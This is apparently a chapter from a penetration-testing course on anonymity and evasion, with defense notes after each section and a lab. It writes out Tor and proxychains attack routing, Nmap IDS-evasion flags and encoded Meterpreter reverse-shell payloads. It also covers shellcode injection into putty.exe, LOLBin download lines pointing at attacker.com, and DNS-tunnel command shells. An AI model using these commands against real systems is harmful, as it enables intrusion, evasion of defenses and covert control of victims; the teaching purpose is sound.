# 15 — Anonymity and Evasion

Anonymity techniques hide the attacker's origin. Evasion techniques bypass security controls — IDS, IPS, AV, firewalls, and honeypots. Understanding these helps defenders build better detection.

> **Legal note:** Anonymity tools are legitimate for privacy. Using them to attack systems you don't own is still illegal regardless of anonymization.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | AV evasion (payload encoding), HTTPS C2, DNS tunneling |
| **L6 Presentation** | Payload obfuscation, encryption of C2 traffic |
| **L5 Session** | Tor circuits, VPN tunnel sessions |
| **L4 Transport** | TCP port manipulation, protocol tunneling |
| **L3 Network** | IP spoofing, source routing, proxy chains |
| **L2 Data Link** | MAC address spoofing |
| **L1 Physical** | Physical anonymity (remote access from untraceable location) |

---

## Logical Order

```
1. Understand your threat model (who is monitoring, what logs exist)
2. Anonymize your network origin (Tor, VPN, proxy chains)
3. Evade network detection (IDS/IPS evasion via Nmap flags)
4. Evade host detection (AV bypass for payloads)
5. Evade logging (slow scans, LOLBins, fileless techniques)
6. Understand detection gaps from a defender's perspective
```

---

## Tools

### Tor and Proxychains

```bash
# Start Tor service
sudo systemctl start tor
sudo systemctl status tor   # confirm running

# Verify Tor is working
curl --socks5-hostname 127.0.0.1:9050 https://check.torproject.org/api/ip

# Configure proxychains
sudo nano /etc/proxychains4.conf
# At bottom, ensure:
# [ProxyList]
# socks5 127.0.0.1 9050

# Route any tool through Tor
proxychains nmap -sT -p 80,443 target.com   # TCP connect only (no raw sockets over Tor)
proxychains curl http://target.com
proxychains sqlmap -u "http://target.com/page.php?id=1"
proxychains hydra -l admin -P /tmp/pass.txt http-get://target.com

# Tor Browser (GUI)
tor-browser    # or launch from application menu

# Note: UDP and ICMP don't route through Tor — TCP only
# Note: Tor is slow; don't use --flood or high-rate scans through it
```

**OSI Layer:** L3, L4, L5  
**Weakness exposed (defense):** Tor exit node visibility — destination server sees exit node IP  
**Defense side:** Block Tor exit node IPs; monitor for Tor fingerprints; require auth not just IP allow

---

### MAC Address Spoofing

```bash
# View current MAC
ip link show eth0
macchanger -s eth0

# Change to random MAC
sudo ip link set eth0 down
sudo macchanger -r eth0
sudo ip link set eth0 up

# Change to specific MAC
sudo ip link set eth0 down
sudo macchanger -m AA:BB:CC:DD:EE:FF eth0
sudo ip link set eth0 up

# Revert to permanent MAC
sudo macchanger -p eth0

# Use case: bypass MAC-based access control (802.1X bypass if MAC-auth fallback)
# After seeing an authorized MAC via monitoring, spoof it
```

**OSI Layer:** L2  
**Weakness exposed:** MAC-based access control is bypassable  
**Defense:** Use 802.1X with certificate auth (EAP-TLS), not MAC-auth fallback alone

---

### Nmap Evasion Techniques

```bash
# Slow scan (T0 = paranoid, 5 min between probes)
sudo nmap -sS -T0 192.168.56.102

# Fragmented packets (may confuse some IDS)
sudo nmap -sS -f 192.168.56.102
sudo nmap -sS -ff 192.168.56.102   # 16-byte fragments

# Decoy scan (hide real IP among fake source IPs)
sudo nmap -sS -D 10.0.0.1,10.0.0.2,ME,10.0.0.3 192.168.56.102
# ME = real IP buried among decoys

# Idle scan (use a zombie host — completely blind, source IP = zombie)
sudo nmap -sI zombie_ip:port target_ip

# Source port manipulation (bypass misconfigured firewalls allowing DNS)
sudo nmap -sS --source-port 53 192.168.56.102

# Bad checksum (some IDS only check valid packets)
sudo nmap -sS --badsum 192.168.56.102

# Randomize host order (less obvious sequential scanning pattern)
sudo nmap -sS --randomize-hosts 192.168.56.0/24

# Spoof source IP (responses don't come back to you — only useful for firewalking)
sudo nmap -sS -S 10.0.0.5 -e eth0 192.168.56.102

# Data length padding (make packets look less like Nmap)
sudo nmap -sS --data-length 25 192.168.56.102

# Timing + fragmentation combined
sudo nmap -sS -T2 -f -D 10.0.0.1,ME 192.168.56.102
```

**OSI Layer:** L3 (IP-level), L4 (TCP)  
**Weakness exposed:** IDS signatures tuned for default Nmap behavior  
**Defense:** Anomaly-based IDS (not just signature); rate-limit all source IPs; alert on fragmented probes

---

### AV / EDR Evasion (Payload Obfuscation)

```bash
# --- msfvenom encoding (basic — often detected) ---
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=192.168.56.1 LPORT=4444 \
  -e x64/xor_dynamic -i 10 \
  -f exe -o /tmp/encoded.exe

# --- Shellter (PE injection — injects shellcode into legitimate PE) ---
sudo apt install shellter -y
# Interactive mode: inject into putty.exe
shellter
# Select automatic mode
# Select PE to inject into: /tmp/putty.exe
# Select payload: Metasploit reverse_tcp
# Output: modified putty.exe with injected shellcode

# --- Veil Framework ---
sudo apt install veil -y
veil

# Menu: Evasion
# List payloads: list
# Use: use 15   (e.g. powershell/meterpreter/rev_tcp)
# Options: set LHOST 192.168.56.1; set LPORT 4444
# Generate: generate
# Output: /var/lib/veil/output/

# --- PowerShell AMSI Bypass (educational) ---
# Obfuscated AMSI bypass (run in constrained PowerShell)
# Reference: S3cur3Th1sSh1t/Amsi-Bypass-Powershell

# --- Living Off the Land (LOLBins — use Windows built-in tools) ---
# No custom payload needed:
# regsvr32 /s /n /u /i:http://attacker.com/file.sct scrobj.dll
# mshta http://attacker.com/payload.hta
# certutil -urlcache -split -f http://attacker.com/nc.exe C:\nc.exe

# --- Check payload against Defender before delivery ---
# (from an isolated Windows VM)
# MpCmdRun.exe -Scan -ScanType 3 -File C:\payload.exe
```

**OSI Layer:** L7 (AV operates at application/file layer), L6 (encoding)  
**Weakness exposed:** Signature-based AV is bypassable via encoding; LOLBins bypass application whitelisting  
**Defense:** Behavioral EDR (CrowdStrike, SentinelOne); AMSI integration; PowerShell logging; LOLBin monitoring via Sysmon

---

### DNS Tunneling (C2 / Data Exfil)

```bash
# iodine — tunnel IP over DNS
# On attacker VPS (requires DNS control for a domain):
iodined -f 10.0.0.1 tunnel.attacker.com

# On target:
iodine -f -P password tunnel.attacker.com
# Creates a DNS tunnel to 10.0.0.1 — full IP connectivity over DNS

# dnscat2 — command shell over DNS
# Server (attacker VPS):
ruby dnscat2.rb tunnel.attacker.com

# Client (target — compiled dnscat2 binary):
dnscat --secret=mysecret tunnel.attacker.com
# → interactive command session through DNS
```

**OSI Layer:** L7 (DNS), L4 (UDP 53), L3  
**Weakness exposed:** Firewalls that allow DNS outbound — DNS tunneling bypasses them  
**Defense:** DNS monitoring for high query rates/long subdomains; DNS Security (RPZ); block external DNS resolvers

---

### Firewall / IDS Evasion via Protocol Tunneling

```bash
# SSH tunneling (port forwarding)
# Forward local port 8080 to internal host's port 80 through SSH
ssh -L 8080:192.168.1.5:80 user@gateway
# Now: curl http://localhost:8080 → reaches 192.168.1.5:80 through firewall

# Reverse SSH tunnel (attacker opens port on victim)
# On victim:
ssh -R 4444:localhost:22 attacker@192.168.56.1
# On attacker: ssh -p 4444 victim@localhost

# ICMP tunneling (ptunnel)
sudo apt install ptunnel -y
# On server:
sudo ptunnel
# On client:
sudo ptunnel -p server_ip -lp 8000 -da 192.168.1.5 -dp 22
ssh -p 8000 user@localhost   # SSH through ICMP
```

**OSI Layer:** L3 (ICMP), L4 (SSH/TCP), L7 (application tunneled)  
**Weakness exposed:** Firewalls that inspect only headers, not content (DPI needed)  
**Defense:** Deep packet inspection (DPI); SSL inspection; block outbound ICMP; monitor DNS anomalies

---

## Hands-On Lab Scenario

```bash
# Step 1 — Set up Tor
sudo systemctl start tor
curl --socks5-hostname 127.0.0.1:9050 https://check.torproject.org/api/ip

# Step 2 — TCP connect scan through Tor (slow but anonymous)
proxychains nmap -sT -p 80,443,22 testphp.vulnweb.com

# Step 3 — Nmap IDS evasion in lab
# Generate a "loud" baseline scan:
sudo nmap -sS 192.168.56.102
# View alerts in Snort/Suricata IDS

# Then: evade with timing + fragmentation + decoy
sudo nmap -sS -T2 -f -D 10.0.0.1,10.0.0.2,ME 192.168.56.102
# Compare IDS alert count

# Step 4 — MAC spoof before connecting
sudo ip link set eth0 down
sudo macchanger -r eth0
sudo ip link set eth0 up
ip link show eth0 | grep link

# Step 5 — Generate encoded Meterpreter payload
msfvenom -p linux/x64/meterpreter/reverse_tcp \
  LHOST=192.168.56.1 LPORT=4444 \
  -e x64/xor_dynamic -i 5 -f elf -o /tmp/evasive_shell.elf
# Scan with clamscan before uploading to test detection
clamscan /tmp/evasive_shell.elf
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| Signature-only AV | Encoded/obfuscated payloads undetected | Behavioral EDR; script logging |
| IDS with only Nmap default signatures | Slow/fragmented scans bypass detection | Anomaly-based detection; baseline traffic profiles |
| Outbound DNS unrestricted | DNS tunneling for C2 | DNS monitoring; block external resolvers; use RPZ |
| MAC-auth as sole access control | MAC spoofing bypasses it | 802.1X with EAP-TLS certificates |
| No DPI on firewall | Protocol tunneling (SSH, ICMP, DNS) | Next-gen firewall with DPI; SSL inspection |
| No PowerShell logging | LOLBin attacks invisible | Enable ScriptBlockLogging; Sysmon; Module logging |
| No network flow analysis | Slow exfiltration undetected | NetFlow/IPFIX monitoring; DLP; anomaly detection |
